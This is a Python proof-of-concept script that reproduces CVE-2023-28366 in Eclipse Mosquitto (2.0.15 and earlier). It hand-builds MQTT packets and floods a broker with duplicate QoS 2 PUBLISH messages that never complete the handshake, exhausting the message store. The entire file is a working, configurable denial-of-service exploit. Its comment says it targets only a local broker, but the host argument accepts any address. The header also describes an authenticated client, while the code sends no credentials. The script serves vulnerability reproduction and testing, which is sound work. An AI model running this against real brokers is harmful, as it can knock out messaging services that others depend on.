#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
# Copyright (c) 2026 Nishant Singh <nsinghksw@gmail.com>
#
# Trigger for CVE-2023-28366 in Eclipse Mosquitto (<= 2.0.15).
# An authenticated MQTT v3.1.1 client sends many QoS 2 PUBLISH packets that
# reuse the same packet identifier and never completes the QoS 2 handshake
# (it ignores the PUBREC and never sends PUBREL). On vulnerable brokers each
# duplicate is stored again, leaking one message-store entry per duplicate.
# Fixed in 2.0.16.
#
# This speaks the MQTT wire protocol over a raw TCP socket so that no MQTT
# client library is required. It is a controlled reproduction against a broker
# the operator runs locally, not an attack tool.
import socket, struct, sys, time, argparse


def remaining_length(n):
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out.append(b | 0x80)
        else:
            out.append(b)
            break
    return bytes(out)


def connect_packet(client_id):
    # MQTT 3.1.1 CONNECT, clean session, no will, no auth.
    payload = struct.pack("!H", len(b"MQTT")) + b"MQTT"
    payload += bytes([4])          # protocol level 4 = 3.1.1
    payload += bytes([0x02])       # connect flags: clean session
    payload += struct.pack("!H", 60)  # keepalive
    cid = client_id.encode()
    payload += struct.pack("!H", len(cid)) + cid
    return bytes([0x10]) + remaining_length(len(payload)) + payload


def publish_qos2_dup(topic, mid, payload):
    tb = topic.encode()
    body = struct.pack("!H", len(tb)) + tb + struct.pack("!H", mid) + payload
    # type=3 PUBLISH, DUP=1(0x08), QoS=2(0x04) -> 0x3C
    return bytes([0x3C]) + remaining_length(len(body)) + body


def recv_some(sock):
    try:
        return sock.recv(4096)
    except (socket.timeout, OSError):
        return b""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=1883)
    ap.add_argument("--count", type=int, default=20000,
                    help="number of duplicate QoS2 PUBLISH packets")
    ap.add_argument("--mid", type=int, default=1)
    ap.add_argument("--payload-bytes", type=int, default=64)
    ap.add_argument("--settle", type=float, default=0.0)
    ap.add_argument("--hold", type=float, default=0.0, help="keep connection open this many seconds after sending")
    ap.add_argument("--unique-mids", action="store_true", help="use incrementing packet ids (wraps at 65535)")
    args = ap.parse_args()

    s = socket.create_connection((args.host, args.port), timeout=10)
    s.settimeout(2.0)
    s.sendall(connect_packet("cve-2023-28366-dup"))
    connack = recv_some(s)
    if len(connack) < 4 or connack[0] != 0x20 or connack[3] != 0x00:
        print(f"CONNACK not accepted: {connack!r}", file=sys.stderr)
        sys.exit(1)

    payload = bytes([0x41]) * args.payload_bytes
    sent = 0
    for i in range(args.count):
        mid = args.mid if not args.unique_mids else (1 + (i % 65535))
        pkt = publish_qos2_dup("cve/topic", mid, payload)
        try:
            s.sendall(pkt)
            sent += 1
        except OSError as e:
            print(f"send stopped at {sent}: {e}", file=sys.stderr)
            break
        # Drain PUBRECs so the socket buffer does not fill; never send PUBREL.
        if (i & 0x3F) == 0:
            recv_some(s)
    # Give the broker a moment to process the backlog.
    time.sleep(0.2)
    recv_some(s)
    if args.settle:
        time.sleep(args.settle)
    mdesc = "incrementing mids" if args.unique_mids else f"mid={args.mid}"
    print(f"sent {sent} QoS2 PUBLISH ({mdesc})", flush=True)
    if args.hold:
        # Keep the session open so the broker retains the outstanding state
        # (a clean-session client's messages are freed on disconnect).
        time.sleep(args.hold)
    try:
        s.close()
    except OSError:
        pass


if __name__ == "__main__":
    main()
